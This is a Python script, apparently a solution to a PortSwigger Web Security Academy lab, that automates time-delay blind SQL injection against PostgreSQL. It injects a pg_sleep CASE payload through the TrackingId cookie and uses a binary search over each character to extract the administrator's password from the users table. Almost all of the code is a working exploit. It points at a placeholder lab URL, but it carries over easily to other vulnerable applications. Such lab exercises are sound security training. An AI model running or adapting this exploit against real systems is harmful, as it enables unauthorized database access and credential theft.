#!/usr/bin/env python3
"""
Time Delay Blind SQL Injection - Full Password Extractor
PortSwigger Web Security Academy - Blind SQL injection with time delays

PostgreSQL payload (TrackingId cookie):
  ';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,<pos>,1)='<c>')
               THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
True  → response time >= SLEEP_THRESHOLD  (pg_sleep triggered)
False → response time <  SLEEP_THRESHOLD  (no delay)

Uses binary search per character: ~5-6 requests/char instead of 36.
"""

import re
import sys
import time
import string
import requests
from urllib.parse import quote

TARGET_URL   = "https://<LAB-ID>.web-security-academy.net"
SESSION      = "<your-session-cookie>"
TRACKING_ID  = "<your-tracking-id>"
PASSWORD_LEN = 20

CHARSET          = string.digits + string.ascii_lowercase   # 0-9a-z sorted by ASCII
SLEEP_SECS       = 10
SLEEP_THRESHOLD  = 7
REQUEST_TIMEOUT  = 30

# ---------- helpers ----------

def get_csrf(session: requests.Session) -> str:
    resp = session.get(
        f"{TARGET_URL}/login",
        headers={"Cookie": f"session={SESSION}"},
        timeout=REQUEST_TIMEOUT,
    )
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text)
    if not m:
        raise RuntimeError("CSRF token not found")
    return m.group(1)

def inject(session: requests.Session, condition: str) -> bool:
    """
    Wraps `condition` in the time-delay CASE payload and returns True on delay.
    Cookie is built manually so ';' is encoded as %3B and never breaks the header.
    """
    raw_payload = (
        f"{TRACKING_ID}'"
        f";SELECT CASE WHEN ({condition})"
        f" THEN pg_sleep({SLEEP_SECS}) ELSE pg_sleep(0) END FROM users--"
    )
    encoded_payload = quote(
        raw_payload,
        safe="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-._~'()=<>*",
    )
    cookie_header = f"TrackingId={encoded_payload}; session={SESSION}"

    csrf = get_csrf(session)
    data = {"csrf": csrf, "username": "administrator", "password": "x"}

    t0 = time.time()
    session.post(
        f"{TARGET_URL}/login",
        headers={"Cookie": cookie_header},
        data=data,
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
    )
    return (time.time() - t0) >= SLEEP_THRESHOLD

# ---------- extraction ----------

def get_char(session: requests.Session, pos: int) -> str | None:
    """Binary search over CHARSET to find the character at password[pos]."""
    lo, hi = 0, len(CHARSET) - 1
    while lo <= hi:
        mid = (lo + hi) // 2
        char = CHARSET[mid]
        cond_gt = f"username='administrator' AND SUBSTRING(password,{pos},1)>'{char}'"
        cond_eq = f"username='administrator' AND SUBSTRING(password,{pos},1)='{char}'"
        if inject(session, cond_gt):
            lo = mid + 1
        elif inject(session, cond_eq):
            return char
        else:
            hi = mid - 1
    return None

def extract_password(session: requests.Session, length: int) -> str:
    password = ""
    for pos in range(1, length + 1):
        char = get_char(session, pos)
        if char is None:
            print(f"\n[-] Could not resolve char at position {pos}, stopping.")
            break
        password += char
        print(f"[+] pos {pos:>2}/{length}  char='{char}'  →  {password}")
        sys.stdout.flush()
    return password

# ---------- main ----------

def main():
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
    })

    print(f"[*] Extracting {PASSWORD_LEN}-char password via time-delay binary search...\n")
    password = extract_password(session, PASSWORD_LEN)

    print(f"\n{'='*40}")
    print(f"[+] Administrator password: {password}")
    print(f"{'='*40}")

if __name__ == "__main__":
    main()
